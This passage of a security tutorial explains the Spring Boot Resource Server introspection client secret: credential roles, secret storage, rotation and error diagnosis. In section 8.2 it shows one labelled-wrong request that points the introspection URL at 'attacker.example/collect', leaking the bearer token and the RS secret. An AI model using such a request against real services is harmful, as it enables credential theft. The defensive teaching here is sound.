# Introspection Client Secret

An API written in **Spring Boot** receives an `Authorization: Bearer ...` header containing an **opaque access token**. To know whether the token is still valid, has the right `audience`, and which `scope`s were granted, the **Resource Server (RS)** typically calls the **introspection endpoint** of the **Authorization Server (AS)** per **RFC 7662**. However, the AS should not let any system on the Internet freely submit any token to retrieve metadata. The RS needs to be authenticated and **authorized to introspect** the tokens it is responsible for handling.

In Spring Security Resource Server configuration, the **introspection client secret** is the secret used to **authenticate the RS's identity to the AS when calling the introspection endpoint**. The name "client secret" is easily confused because an OAuth system also has an OAuth client that requests access tokens for users. These are **two different roles**, and they may have completely different IDs and credentials.

The lesson **"Introspection client secret"** belongs to the **Spring Boot configuration** chapter of the **SECURITY_TOKEN_SECURITY_OPAQUE_TOKEN** module. Its content explains the nature, `spring.security.oauth2.resourceserver.opaquetoken.client-secret` configuration, secret management, least privilege, HTTP Basic/TLS, rotation, observability, 401/403 errors, AS outages, caching, revocation, and testing in real-world environments.

**Example scope:** Spring Boot **3.x** and Spring Security **6.x**, Java 17+, servlet/MVC unless stated otherwise. APIs/classes and properties must be cross-checked against actual dependency versions during implementation. Examples use the `example` domain and dummy credentials, **never real tokens or secrets**.

> **Principle:** The introspection client secret **proves that the introspection caller is a client/RS trusted by the AS**. It **does not** prove the request's Bearer access token is active, **does not** replace audience/scope/tenant checks, and **is not** a secret to send down to the browser.

## 1. Three Different Types of Credentials in the Same Request

Suppose:

- The Browser/BFF has an **opaque access token** T to call the Orders API.
- The Orders API is a **Spring Boot Resource Server**.
- The AS has the endpoint `https://auth.example/oauth2/introspect`.
- The AS issues the Orders RS an **introspection client ID** and an **introspection client secret**.

Diagram:

```mermaid
sequenceDiagram
    autonumber
    participant C as OAuth Client / BFF
    participant R as Spring Orders Resource Server
    participant AS as Authorization Server
    C->>R: Authorization: Bearer T
    Note over C,R: T là access token dùng gọi Orders API
    R->>AS: POST /introspect, token=T
    Note over R,AS: RS dùng introspection client ID + secret để tự xác thực
    AS->>AS: Xác thực RS, kiểm tra quyền introspection
    AS->>AS: Tra trạng thái T và chính sách token
    AS-->>R: active, aud, scope, exp, sub...
    R->>R: Kiểm tra active, audience, scope và domain policy
    R-->>C: 200 / 401 / 403 / 503
```

Three objects to distinguish:

| Object | Who owns/presents it? | Sent where? | What is it used for? |
| --- | --- | --- | --- |
| **Access token T** | OAuth client/BFF | Resource Server; RS forwards the token to AS via introspection | Proves API access rights within the scope granted by the AS |
| **Introspection client ID** | RS | Authorization Server | Identifies the caller asking about token status |
| **Introspection client secret** | RS, stored server-side | Authorization Server, in the configured client authentication method | Authenticates the caller of the introspection request |

**Do not take the `client_secret` of a browser SPA or the secret of the OAuth client requesting tokens and share it with the RS by default.** The AS can register a separate **confidential client/service identity** for the RS to restrict introspection permissions.

### 1.1. `client_id` in Token Metadata Is Not Necessarily the RS's ID

The introspection response may return:

```json
{
  "active": true,
  "client_id": "dashboard-web",
  "sub": "user-42",
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "exp": 1893456000
}
```

`client_id=dashboard-web` is the OAuth client associated with **the issued token**. Meanwhile, the RS calls introspection using:

```text
RS introspection client ID = orders-resource-server
RS introspection secret    = [chỉ nằm trong cấu hình bảo mật RS]
```

**Do not conclude** that the two `client_id`s must be the same. An OAuth client can request tokens for multiple RSs, and each RS has its own introspection credential.

### 1.2. The Introspection Credential Is Not a Token to Call the API

If an attacker learns the introspection secret, they **do not automatically have permission to call the Orders API as a user**. However, they can **impersonate the RS when contacting the AS** if they also have the identifier and appropriate network access, and then query metadata for tokens within the scope allowed by the AS. That can leak sensitive information or cause unwanted load; therefore, this credential remains a **high-value security secret**.

If an attacker obtains both the introspection credential and a stolen token, the risk also depends on AS/RS policies; do not assume the introspection credential allows minting new access tokens. **Permission to query status** and **permission to issue/revoke tokens** must be separated.

## 2. Why Does the Introspection Endpoint Need Caller Authentication?

Per **RFC 7662**, the introspection endpoint is a protected endpoint. The AS must control **who is allowed to introspect tokens**, using authentication and authorization appropriate to the architecture; **client authentication** or another protection mechanism may be applied.

An inactive token may receive:

```json
{
  "active": false
}
```

But when active, metadata may contain:

```json
{
  "active": true,
  "sub": "user-42",
  "client_id": "dashboard-web",
  "aud": "https://api.orders.example",
  "scope": "orders.read",
  "exp": 1893456000
}
```

These fields can reveal subject/client relationships, API scopes, lifetimes, or other information. If the endpoint is public without authentication, it can become a **token oracle**: attackers try batches of tokens and query additional metadata.

### 2.1. Two Separate Checks at the AS

```text
1. Xác thực caller introspection:
   "Bạn có thật sự là orders-resource-server không?"

2. Ủy quyền caller introspection:
   "orders-resource-server có được hỏi trạng thái token T này không?"

3. Xác định token status:
   "T hiện active hay inactive theo trạng thái và policy AS?"
```

An authenticated caller **is not automatically** allowed to introspect every token of every issuer/tenant/resource. The AS may restrict metadata or return inactive per policy. The RS must not skip audience/scope checks based on the assumption that the AS already filtered on its behalf unless the contract guarantees it.

### 2.2. Relationship to Token Status

| Introspection result | Primary meaning | Should NOT be inferred |
| --- | --- | --- |
| HTTP 200 + `active: true` | AS confirms the token is active in context | Caller has all permissions on the API |
| HTTP 200 + `active: false` | Token is not active per AS | Introspection secret is wrong |
| HTTP 401 from AS | RS caller authentication may be wrong/expired | User token is definitely revoked |
| HTTP 403 from AS | RS caller lacks permission to query | Token is definitely inactive |
| AS HTTP 5xx/timeout | Fresh status was not received | Access can be granted without verification |
| Metadata missing `aud` required by contract | Insufficient facts for RS | Allowed to skip audience check |

**HTTP 401 from the introspection endpoint differs from HTTP 401 that the Orders API returns to the client.** Operational causes must be separated from the state of the user's token.

## 3. Introspection Request Using HTTP Basic Client Authentication

The common configuration of Spring Security Resource Server with `client-id` and `client-secret` uses **HTTP Basic authentication** when calling the introspection endpoint.

Illustrative example:

```http
POST /oauth2/introspect HTTP/1.1
Host: auth.example
Authorization: Basic <base64-encoded-client-auth-value>
Content-Type: application/x-www-form-urlencoded
Accept: application/json

token=opq_EXAMPLE_ACCESS_TOKEN&token_type_hint=access_token
```

Here:

- The `Authorization: Basic ...` header is the **RS → AS credential**.
- The `token=...` body is the **access token that the RS needs to verify**.
- `token_type_hint=access_token` is an **optional hint** per RFC 7662.
- The connection must use **TLS and server authentication**.
- The AS can authenticate the caller and apply an **introspection access policy** before returning metadata.

### 3.1. Two Authorization Headers Belong to Two Different Requests

First request:

```http
GET /api/orders/ord-123 HTTP/1.1
Host: api.orders.example
Authorization: Bearer opq_EXAMPLE_ACCESS_TOKEN
```

Second request — **created by the RS**, not the browser client:

```http
POST /oauth2/introspect HTTP/1.1
Host: auth.example
Authorization: Basic <orders-resource-server-credentials>
Content-Type: application/x-www-form-urlencoded

token=opq_EXAMPLE_ACCESS_TOKEN
```

Confusing these leads to many mistakes:

1. Forwarding the user's `Authorization: Bearer ...` directly as the caller credential when calling the AS.
2. Taking the RS's `Basic` credential and returning it to a client/debug endpoint.
3. Sending `client_secret` in the query string or HTTP GET.
4. Sharing an overly broad account/secret across all RSs.

### 3.2. HTTP Basic Does Not Mean Sending Secrets in Plaintext Over the Internet

HTTP Basic encodes the credential to represent it in the header; **Base64 is not security encryption**. Its safety depends on **HTTPS/TLS**, hostname/certificate verification, and secret management at the endpoints.

Do not write:

```text
Basic = encryption(secret)  // SAI
```

Instead, understand:

```text
Basic Authorization header:
  credential representation using Base64

Transport security:
  authenticated TLS connection to trusted AS
```

With OAuth 2.0 client-password authentication, encoding of ID/password must follow protocol rules and compatible libraries; **do not manually concatenate Base64 strings without escaping** if the name or secret contains special characters.

### 3.3. HTTP Basic Is Only One Authentication Method

The AS may require one of the other forms:

| Method | Characteristics | Suitable when |
| --- | --- | --- |
| **`client_secret_basic`** | Client ID/secret in Basic Authorization header | Supported by AS and Spring default config |
| **`client_secret_post`** | Client secret in POST form body | Only if required by AS and supported by system |
| **`private_key_jwt`** | RS/client signs assertion with private key | Asymmetric auth and key management needed |
| **mTLS client authentication** | RS authenticates with TLS certificate | Infrastructure has certificate lifecycle |
| **AS-specific method** | API key, service token, or workload identity | Must have specific contract and libraries |

**Do not switch to `client_secret_post` by default just because Basic failed.** If the AS requires mTLS/private-key JWT, the three common Spring Boot properties may **not be sufficient**; an appropriate and tested custom HTTP client/`OpaqueTokenIntrospector` is needed.

## 4. Basic Spring Boot Configuration

In a **Spring MVC Resource Server** application with the dependency:

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
</dependency>
```

Example `application.yml`:

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        opaquetoken:
          introspection-uri: https://auth.example/oauth2/introspect
          client-id: orders-resource-server
          client-secret: ${ORDERS_INTROSPECTION_CLIENT_SECRET}
```

The `${ORDERS_INTROSPECTION_CLIENT_SECRET}` notation is a **Spring property placeholder**; the actual value is loaded from a protected secret source when the application starts or undergoes a controlled configuration refresh. Do not put real secrets in YAML stored in Git.

### 4.1. Meaning of the Three Properties

| Spring Boot property | Purpose | Requirement |
| --- | --- | --- |
| `spring.security.oauth2.resourceserver.opaquetoken.introspection-uri` | Specifies the AS introspection endpoint | HTTPS, trusted endpoint, not caller-supplied |
| `spring.security.oauth2.resourceserver.opaquetoken.client-id` | Identity of the RS when calling the AS | ID registered/authorized by the AS |
| `spring.security.oauth2.resourceserver.opaquetoken.client-secret` | Secret for the AS to authenticate the RS | Server-side secret, not logged/committed |

These are properties for **Resource Server opaque tokens**, distinct from **OAuth Client registration** properties such as `spring.security.oauth2.client.registration.*`. A Spring Boot application can be both an OAuth Client and an RS, but the two sets of credentials must be managed by role.

### 4.2. Configuring `SecurityFilterChain`

An example in Spring Security 6.x:

```java
import org.springframework.context.annotation.Bean;
import org.springframework.context.annotation.Configuration;
import org.springframework.http.HttpMethod;
import org.springframework.security.config.annotation.web.builders.HttpSecurity;
import org.springframework.security.config.annotation.web.configurers.AbstractHttpConfigurer;
import org.springframework.security.config.http.SessionCreationPolicy;
import org.springframework.security.web.SecurityFilterChain;

import static org.springframework.security.config.Customizer.withDefaults;

@Configuration
public class ApiSecurityConfiguration {

    @Bean
    SecurityFilterChain apiSecurity(HttpSecurity http) throws Exception {
        http
            // Chỉ dành cho API dùng Bearer, KHÔNG copy sang BFF cookie-based
            // mà không đánh giá CSRF.
            .csrf(AbstractHttpConfigurer::disable)
            .sessionManagement(sm ->
                sm.sessionCreationPolicy(SessionCreationPolicy.STATELESS)
            )
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/actuator/health").permitAll()
                .requestMatchers(HttpMethod.GET, "/api/orders/**")
                    .hasAuthority("SCOPE_orders.read")
                .requestMatchers(HttpMethod.POST, "/api/orders/**")
                    .hasAuthority("SCOPE_orders.write")
                .anyRequest().denyAll()
            )
            .oauth2ResourceServer(oauth2 ->
                oauth2.opaqueToken(withDefaults())
            );

        return http.build();
    }
}
```

The application will use opaque-token Resource Server support to process access tokens on protected routes, relying on a properly configured `OpaqueTokenIntrospector`.

**Security explanation:**

- `STATELESS` suits a Bearer-token API that does not want to use session authentication.
- Disabling CSRF is **only reasonable under the threat model** of an API that does not rely on auto-sent browser cookies; a BFF/session app needs separate analysis.
- `SCOPE_orders.read` comes from the introspected scope metadata per standard Spring Security mapping.
- `denyAll` for undeclared routes helps avoid accidentally exposing new endpoints.
- This configuration **does not yet describe all audience and object/tenant policy checks**; they must be added per the AS–RS contract.

### 4.3. Auto-Configuration and Custom Introspector

When not replacing `OpaqueTokenIntrospector`, Spring Boot can use the `opaquetoken` properties to build an introspector. However, when the application declares its own `@Bean OpaqueTokenIntrospector` or sets `opaque.introspector(...)`, **it must verify that the custom configuration actually uses the right URI, client ID, client secret, and HTTP client auth**.

Do not assume the secret in YAML will be used automatically if a custom bean has overridden the auto-configuration path.

## 5. Issuing and Managing the Introspection Client Secret at the Authorization Server

Before configuring Spring, there must be an **RS identity permitted by the AS to introspect**.

### 5.1. Example Caller Registration at the AS

Illustrative internal information:

```yaml
# Cấu hình tư duy ở AS, không phải schema OAuth chuẩn.
registered_introspection_caller:
  client_id: orders-resource-server
  authentication_method: client_secret_basic
  allowed_introspection_resources:
    - https://api.orders.example
  allowed_issuers:
    - https://auth.example
  secret_reference: vault://prod/oauth/orders-rs/introspection
  capabilities:
    introspect: true
    issue_tokens: false
    revoke_other_clients_tokens: false
```

**Not every AS has an `allowed_introspection_resources` field or a permission model like this example.** This represents the **control objective**: the RS may only query tokens/information that the API needs.

### 5.2. Least Privilege Principle

- An RS only needs **permission to introspect tokens for its own resource**; it does not inherently need `grant_type=client_credentials` to request access tokens.
- Do not use an AS admin credential as the introspection secret.
- Do not grant tenant-wide token revocation permission to an introspection caller if unnecessary.
- Do not share one secret across all RSs when trust domains can be separated.
- Restrict introspection metadata returned to the caller per contract.
- Have rate limits, monitoring, and secret rotation.
- Attach an owner/team/service identity for investigation if the credential is leaked.

### 5.3. Secret Must Have Sufficient Randomness

The AS should issue secrets with **appropriate entropy** and use server-side credential storage/protection mechanisms. Avoid secrets like:

```text
orders123
company2026
spring-secret
password
```

Do not set the secret to a guessable value and assume TLS is enough. Also do not issue a new secret by copying the credential of a higher-privileged client.

### 5.4. Each Environment Needs Its Own Credential

| Environment | AS endpoint | Caller ID | Secret |
| --- | --- | --- | --- |
| Development | AS dev | `orders-rs-dev` | Separate dev secret |
| Staging | AS staging | `orders-rs-stg` | Separate staging secret |
| Production | AS production | `orders-rs-prod` | Separate production secret |

Do not put production client secrets on developer machines or in testing pipelines. If environments technically share an AS, **scopes/permissions and access control** must still be sufficiently isolated.

## 6. Safe Places to Inject Secrets into Spring Boot

### 6.1. Environment Variable

Placeholder example:

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        opaquetoken:
          introspection-uri: ${OAUTH_INTROSPECTION_URI}
          client-id: ${OAUTH_INTROSPECTION_CLIENT_ID}
          client-secret: ${OAUTH_INTROSPECTION_CLIENT_SECRET}
```

Another option is supplying environment variables directly by relaxed-binding name:

```text
SPRING_SECURITY_OAUTH2_RESOURCESERVER_OPAQUETOKEN_INTROSPECTION_URI
SPRING_SECURITY_OAUTH2_RESOURCESERVER_OPAQUETOKEN_CLIENT_ID
SPRING_SECURITY_OAUTH2_RESOURCESERVER_OPAQUETOKEN_CLIENT_SECRET
```

**Warning:** Environment variables are convenient, but **do not guarantee absolute secrecy by themselves**. Secrets can still appear in process environments, debug dumps, admin consoles, deployment descriptors, or telemetry depending on infrastructure. Only authorized people/services may read process and deployment settings.

### 6.2. Secrets Manager or Vault

A possible model:

```text
Secrets Manager / Vault
     |
     | Workload identity & ACL
     v
Spring Boot Orders RS
     |
     | authenticated introspection call
     v
Authorization Server
```

Requirements:

- Workload identity authenticates with the secret manager.
- Only the Orders RS service may read its own secret.
- The secret is provided at runtime through the chosen protected mechanism.
- Do not print the secret on startup or config refresh.
- Have auditing for secret reads, restricted permissions, and a rotation process.
- Secrets do not reside in Git, container images, or unencrypted backup files.

**There is no need to mandate a specific vault product**; what matters are access control, protection at rest/in transit, lifecycle, and the ability to update configuration.

### 6.3. Container and Kubernetes Secret

A Kubernetes Secret can be used via environment or volume mount depending on infrastructure. Conceptual example (containing no real secret):

```yaml
apiVersion: apps/v1
kind: Deployment
metadata:
  name: orders-resource-server
spec:
  replicas: 2
  selector:
    matchLabels:
      app: orders-resource-server
  template:
    metadata:
      labels:
        app: orders-resource-server
    spec:
      containers:
        - name: orders
          image: registry.example/orders-rs:example
          env:
            - name: OAUTH_INTROSPECTION_CLIENT_SECRET
              valueFrom:
                secretKeyRef:
                  name: orders-rs-introspection
                  key: client-secret
```

Points to remember:

- A Kubernetes Secret object **does not automatically mean end-to-end encryption in every configuration**.
- Protect etcd, RBAC, auditing, encryption at rest, and workload view permissions.
- Do not grant all service accounts permission to list/read every Secret in the namespace.
- With secrets via **environment variables**, the process value usually **does not automatically update** after the Secret object changes.
- With volume-mounted secrets, the file being updated **does not guarantee the Java bean/HTTP client is using the new secret** without a reload mechanism.
- Rolling restart/reconfigure per design is required during rotation.

### 6.4. Configuration Profiles

URLs and caller IDs can be defined in each profile:

```yaml
# application-staging.yml (không chứa secret thật)
spring:
  security:
    oauth2:
      resourceserver:
        opaquetoken:
          introspection-uri: https://auth.staging.example/oauth2/introspect
          client-id: orders-rs-staging
          client-secret: ${STAGING_INTROSPECTION_CLIENT_SECRET}
```

**Do not use profiles to put production secrets into source control.** Do not assume switching profiles via an admin request is a safe way to change the AS or secret while the application is running.

## 7. A System with Multiple Secrets: Distinguish Each Path

In the same Spring Boot app, there may be:

```text
A. spring.security.oauth2.client.registration.dashboard.client-secret
   -> Dùng khi app là OAuth Client xin token (tùy grant/client)

B. spring.security.oauth2.resourceserver.opaquetoken.client-secret
   -> Dùng khi app là Resource Server introspect token

C. Database password
   -> Dùng kết nối database

D. Session encryption/signing key
   -> Dùng bảo vệ session/cookie

E. mTLS private key
   -> Dùng chứng minh danh tính TLS client
```

**There is no default reason to reuse the same secret across A–E.** Separating permissions and lifecycles prevents an incident on one surface from spreading to another.

### 7.1. `client-secret` Is Not `issuer-uri`

When configuring a JWT Resource Server, an application can use `issuer-uri`/`jwk-set-uri` for public key verification. But with **opaque tokens**, the RS usually needs **`introspection-uri`** and caller authentication. Do not use `issuer-uri` as a promise that no secret is needed.

### 7.2. Client Secret Is Not `audience`

Even when the AS authenticates the RS with the right secret, the RS must still verify the token was issued for **the right intended recipient**. An active access token for Billing is not automatically accepted by Orders. **Introspection client authentication and token audience authorization are two separate steps.**

## 8. Security Boundaries to Define

```mermaid
flowchart LR
    subgraph C["Zone 1: Client / Internet"]
        CL["Browser/BFF/Client<br/>Bearer access token"]
    end
    subgraph R["Zone 2: Orders Resource Server"]
        S["Spring Security"]
        V["Introspection secret<br/>chỉ tồn tại server-side"]
    end
    subgraph A["Zone 3: Authorization Server"]
        EP["Introspection endpoint"]
        STATE["Token / grant state"]
    end
    subgraph M["Zone 4: Secret management"]
        VAULT["Vault / Secret Store"]
    end
    CL -->|"Bearer token T"| S
    VAULT -->|"Authenticated workload read"| V
    S -->|"POST token=T + caller auth"| EP
    V -.->|"Client secret for caller auth"| S
    EP --> STATE
    EP -->|"active, aud, scope, exp"| S
```

### 8.1. Key Trust Boundaries

1. **Client → RS:** the access token is a credential not yet verified by the RS.
2. **RS → AS:** must protect **both the token being introspected and the RS's client secret**.
3. **AS → RS:** metadata is only trustworthy if it comes from the configured AS over an authenticated channel.
4. **Secret store → RS:** only the intended workload may read the secret; no leaks via logs.
5. **RS → domain:** an active token does not replace object/tenant authorization.

### 8.2. Do Not Let Clients Specify the Introspection URI

Wrong:

```text
GET /api/orders?introspection_url=https://attacker.example/collect

RS:
  POST token=T + introspection client secret
  đến URL caller vừa gửi
```

The consequence is potentially **leaking both the Bearer token and the RS client secret** if the HTTP client automatically attaches Basic credentials to an attacker-controlled endpoint.

**Correct:** the introspection endpoint is selected from a **trusted configuration/allowlist**, TLS hostname verification is enabled, and redirects to out-of-contract hosts are not automatically followed. Multi-issuer systems must have an authenticated routing strategy, never inferred from arbitrary headers.

## 9. Controlling Transport Security and HTTP Client

### 9.1. Protecting the RS → AS Channel

- Require **HTTPS** in sensitive environments.
- Verify the TLS certificate chain and hostname.
- Never disable certificate verification to "make it work".
- Do not send secrets in URLs or queries.
- Do not send the Basic Authorization header if the HTTP client is redirected to another host.
- If using an egress proxy, identify where the proxy can view/log HTTP metadata.
- Apply an egress allowlist so the RS only calls valid AS endpoints.
- Do not log full outbound HTTP requests/responses.

### 9.2. Timeout, Connection Pool, and Retry

Introspection is a network dependency on the authentication path. The HTTP client should be configured appropriately:

| Parameter | Risk if missing | How to choose |
| --- | --- | --- |
| Connect timeout | Requests hang when AS/network fails | Based on latency budget |
| Read/response timeout | Workers/connections held too long | Based on SLO and AS capacity |
| Connection pool | Too many connections under high load | Limit appropriate to workload |
| Retry/backoff | Load storm during AS outage | Bounded retries for transient errors |
| Circuit breaker | AS failure cascades and takes down RS | Protect dependency, **do not fail open** |
| Response size limit | Abnormal responses exhaust resources | Limit per profile |
| Logging filters | Basic/opaque tokens get logged | Allowlist-based redaction |

Spring Boot **does not by default have a single universal `opaquetoken.timeout` property across all HTTP clients/versions**. If custom timeouts are needed, configure the introspector or transport layer using APIs supported in the **actual Spring Security version**.

### 9.3. HTTP Basic Secret Can Leak Through Debug

Specifically check:

- HTTP client and load balancer wire logs.
- Reverse proxy access logs at the AS.
- Tracing instrumentation capturing `Authorization`.
- Exception handlers printing the entire request.
- APM/SIEM storing outbound headers.
- Startup config dumps, Actuator `/env`, or `/configprops` if improperly managed.

Avoid outputting the secret even in Base64 form, because **Base64 can be decoded**.

## 10. How Does Spring Security Handle the Introspection Secret by Default?

With basic Spring Boot opaque Resource Server configuration:

```yaml
spring:
  security:
    oauth2:
      resourceserver:
        opaquetoken:
          introspection-uri: https://auth.example/oauth2/introspect
          client-id: orders-resource-server
          client-secret: ${ORDERS_INTROSPECTION_CLIENT_SECRET}
```

Spring Boot/Spring Security supports creating an introspector and performing client authentication to the AS using the mechanism supported by the implementation, typically **HTTP Basic**. You do not need to construct the Basic header manually if the AS is compatible.

### 10.1. Do Not Confuse Metadata Scope with Introspection Permission

The AS returns:

```json
{
  "active": true,
  "client_id": "dashboard-web",
  "sub": "user-42",
  "scope": "orders.read",
  "aud": "https://api.orders.example",
  "exp": 1893456000
}
```

Spring Security can map `orders.read` to `SCOPE_orders.read`:

```java
.requestMatchers(HttpMethod.GET, "/api/orders/**")
.hasAuthority("SCOPE_orders.read")
```

However, **successfully logging into introspection with the secret** is only the condition **for the AS to return the token verification result**. The RS must still:

1. Require `active` to be boolean true.
2. Match audience against the Orders API itself.
3. Check scope per action.
4. Check expiration/revocation.
5. Check owner/tenant/ACL.
6. If sender-constrained, verify the DPoP/mTLS proof.

### 10.2. Custom `OpaqueTokenIntrospector` Can Alter the Secret Path

Structural example:

```java
// Pseudocode wiring: customIntrospector phải được tạo từ
// một trusted HTTP introspection delegate với auth đúng.
@Bean
SecurityFilterChain ordersSecurity(
        HttpSecurity http,
        OpaqueTokenIntrospector customIntrospector
) throws Exception {
    http
        .authorizeHttpRequests(auth -> auth
            .requestMatchers("/api/**").authenticated()
            .anyRequest().denyAll()
        )
        .oauth2ResourceServer(oauth2 ->
            oauth2.opaqueToken(opaque ->
                opaque.introspector(customIntrospector)
            )
        );
    return http.build();
}
```

The code snippet is a **structural template**, requiring version-specific imports and wiring to run. If creating a custom introspector, confirm:

- The secret is retrieved from a protected source and used in the right client authentication method.
- The endpoint URI comes from trusted configuration.
- HTTP TLS verification is not disabled.
- The delegate properly checks `active`.
- There is no assumed `active=true` during an AS outage.
- Cache/revocation and metadata validation are not bypassed.
- There are no circular bean dependencies.

**Do not create a custom bean that returns an `OAuth2AuthenticatedPrincipal` with admin privileges when an HTTP call fails** to "solve" a secret problem.

## 11. Verifying the Secret Before Going to Production

An RS onboarding checklist:

| Step | Verification |
| --- | --- |
| 1 | AS has registered the RS caller and exact client auth mechanism |
| 2 | Client ID/secret belong to the right environment |
| 3 | AS restricts caller to introspect only necessary tokens/resources |
| 4 | RS reads secret from an access-controlled source |
| 5 | Endpoint URI uses HTTPS and TLS verification |
| 6 | RS performs the right client auth method, usually Basic |
| 7 | No plaintext secret in application logs |
| 8 | Negative test with wrong secret → AS rejects |
| 9 | Introspection `active:false` → RS rejects token |
| 10 | Audience/scope/object validation works |
| 11 | AS outage → fail closed per policy |
| 12 | Rotation schedule and responsible owner exist |
| 13 | Canary/rolling restart does not leak secret |
| 14 | Secret access and caller authentication failures are audited |
| 15 | Runtime health/metrics do not output credentials |

### 11.1. Authorizing Introspection by Resource

In an ideal model:

```text
orders-rs
    can introspect tokens intended for Orders
    cannot introspect arbitrary Billing tokens
    cannot revoke unrelated grants
    cannot mint user tokens

billing-rs
    can introspect Billing tokens
    cannot inspect Orders user metadata without explicit authorization
```

Not every AS supports fine-grained policies at this level; when unsupported, document the **residual risk** and compensate with network/credential separation, audience checks, and monitoring.

## 12. Rotating the Introspection Client Secret Safely

**Rotation** aims to replace old secret A with new secret B without breaking the RS's ability to authenticate with the AS.

### 12.1. Overlapping Two-Credential Model

If the AS supports both A and B simultaneously during a transition window:

```mermaid
sequenceDiagram
    autonumber
    participant S as Security / Secrets Manager
    participant AS as Authorization Server
    participant R1 as Orders RS replica 1
    participant R2 as Orders RS replica 2
    S->>AS: Đăng ký secret B (giữ A tạm thời)
    S->>R1: Cấp B qua kênh bảo vệ
    R1->>AS: Introspect với B
    AS-->>R1: Authenticated
    S->>R2: Cấp B
    R2->>AS: Introspect với B
    AS-->>R2: Authenticated
    S->>S: Xác minh mọi instance đã chuyển sang B
    S->>AS: Disable/revoke secret A
    R1->>AS: Introspect với B
    AS-->>R1: Authenticated
```

Procedure:

1. **Inventory:** identify client ID, issuer, replicas, environment, owner, and how the RS loads the secret.
2. **Prepare secret B:** AS allows A/B to be valid concurrently if the capability supports it.
3. **Distribute B:** via vault/secret manager, not via chat/tickets.
4. **Reload/rolling restart:** update RS to use B; do not assume hot reload if the HTTP client bean holds the old secret.
5. **Verify canary:** introspection with B, active tokens match policy, latency and 401/403 do not increase.
6. **Verify all replicas:** regions, old deployments, jobs, sidecars, fallback AS endpoints.
7. **Disable A:** only after ensuring no valid instance still uses A, except in a compromise emergency requiring immediate disablement.
8. **Monitor:** AS logs for failed caller auth, RS error rate, request latency.
9. **Audit:** rotation ID, old-secret disabled time, and pass evidence.

### 12.2. If the AS Only Supports One Active Secret

Do not claim zero-downtime rotation if the AS does not allow A/B overlap. You need to:

- Check whether the AS supports creating a **new client registration** or another credential rollover mechanism.
- Plan timing, canary, availability impact, and rollback.
- Possibly create a new caller ID for B, then switch the RS and disable the old ID if the AS supports it.
- If no overlap exists, define the possible introspection failure window, fail closed, and communicate operationally.
- Evaluate unexpired cache only per security policy; do not use infinite caching to mask rotation errors.

**Do not change the secret at the AS first and leave every RS continuing to use A without a prepared strategy.**

### 12.3. Rotation with Multiple Replicas

```text
Replica 1: secret B
Replica 2: secret B
Replica 3: secret A (pod cũ chưa được restart)
AS: A disabled
```

Replica 3 calling introspection may get a 401 from the AS even though the user's token **is active**. Rollout/readiness/metrics are needed to spot un-updated replicas and avoid mistakenly blaming user token expiration.

### 12.4. Do Not Rotate Both Ends Out of Sync

A state table:

| AS accepts | RS is using | Expected result |
| --- | --- | --- |
| A | A | OK |
| A+B | A | OK |
| A+B | B | OK |
| B | B | OK |
| B | A | **Caller authentication fail** |
| A | B | **Caller authentication fail** |

With an AS accepting only one secret, an approved procedure must be used to narrow or manage downtime.

### 12.5. Compromised Secrets Are Handled Differently from Scheduled Rotation

If A has been leaked, do not mechanically wait out the normal rollout schedule:

1. Contain the leak source and determine who could read the secret.
2. Decide urgency and the scope of affected callers.
3. Disable A as soon as possible per risk policy; temporary introspection interruption may be acceptable if needed.
4. Issue B via a protected source and update the RS.
5. Audit introspection requests using caller ID A prior to disablement.
6. Assess which metadata/tokens were queried or further exposed.
7. Verify the new secret does not continue leaking into the same pipeline.
8. Monitor RS fail-closed behavior and restore availability safely.

**Rotating an introspection secret does not automatically revoke access tokens that the AS has already issued.** If other tokens are suspected of also being taken, handle the token/grant incident separately per AS policy.

## 13. Secret Exposure: Threat Model and Impact

### 13.1. If Only the Introspection Secret Is Leaked

An attacker can:

- Attempt to impersonate the RS to call introspection from places with network access.
- Query the status of tokens they already possess or can guess within the scope permitted by the AS.
- Harvest token metadata if the AS returns too much.
- Increase load on the AS if rate limiting is weak.

However, the attacker **does not automatically gain permission to call the API with an arbitrary raw token** just by knowing the introspection secret. They still need a valid access token / other route conditions.

### 13.2. If an Access Token Is Also Leaked

Someone possessing both an active AT and the introspection secret can both probe the API and query the AS. The risk of the **AT** also depends on scope/audience, expiration, revocation, and DPoP/mTLS binding. The **AT must be revoked separately** if compromise is possible.

### 13.3. If the RS Caller Has Overly Broad Permissions

If the AS issues the same secret to all RSs, compromising one Orders replica could let an attacker query metadata of tokens meant for Billing/HR/Admin. This is **blast radius from missing least privilege**, not something RFC 7662 permits by default.

### 13.4. Additional Safeguards

- Network egress/ingress restrictions to the AS.
- AS caller authorization by resource.
- mTLS or workload identity where appropriate.
- Short rotation lifecycle per policy.
- Rate limits, anomaly detection, and AS auditing.
- Do not return unnecessary metadata to the RS.
- Separate secrets/identities across tenants/regions per threat model.

## 14. 401 Error Case: Wrong Secret, Expired, or Wrong Method

### 14.1. Example of AS Rejecting Caller

```http
HTTP/1.1 401 Unauthorized
WWW-Authenticate: Basic realm="oauth2-introspection"
Cache-Control: no-store
```

This is a response **from the AS to the Orders RS**. It can happen when:

- Client ID is wrong.
- Client secret is wrong or has been rotated/disabled.
- The AS is currently accepting a different credential.
- The RS sent Basic, but the AS requires another method.
- The secret contains special characters and a custom encoder handled them wrongly.
- The RS read the wrong environment/profile or vault secret version.
- An HTTP client proxy stripped the Authorization header.
- The AS credential registration was deleted or had permissions changed.

Do not conclude the user has an invalid Bearer token solely from an introspection HTTP 401.

### 14.2. Ordered Diagnosis

1. Check that the **AS endpoint** in use matches the right environment/issuer.
2. Check that the configured **client ID** is the RS caller, not the token-issuing client.
3. Check whether the **AS registration** requires `client_secret_basic`, `private_key_jwt`, or mTLS.
4. Check the **secret version** being read by the RS, without printing raw values.
5. Check whether the error appeared after a **rotation/deploy**.
6. Check whether it affects **all replicas** or only one pod/region.
7. Check whether proxies/network/TLS altered headers.
8. Run a contract test in an **authorized** environment with synthetic tokens/credentials.
9. If secret exposure is suspected, trigger incident response rather than just retrying.
10. After fixing, verify the RS handles active/inactive tokens properly without failing open.

### 14.3. Do Not Print the Secret for Debugging

Wrong:

```java
// Không thực hiện:
log.info("introspectionSecret={}", clientSecret);
```

Safer:

```text
Introspection caller: orders-resource-server
Target AS (configured): https://auth.example
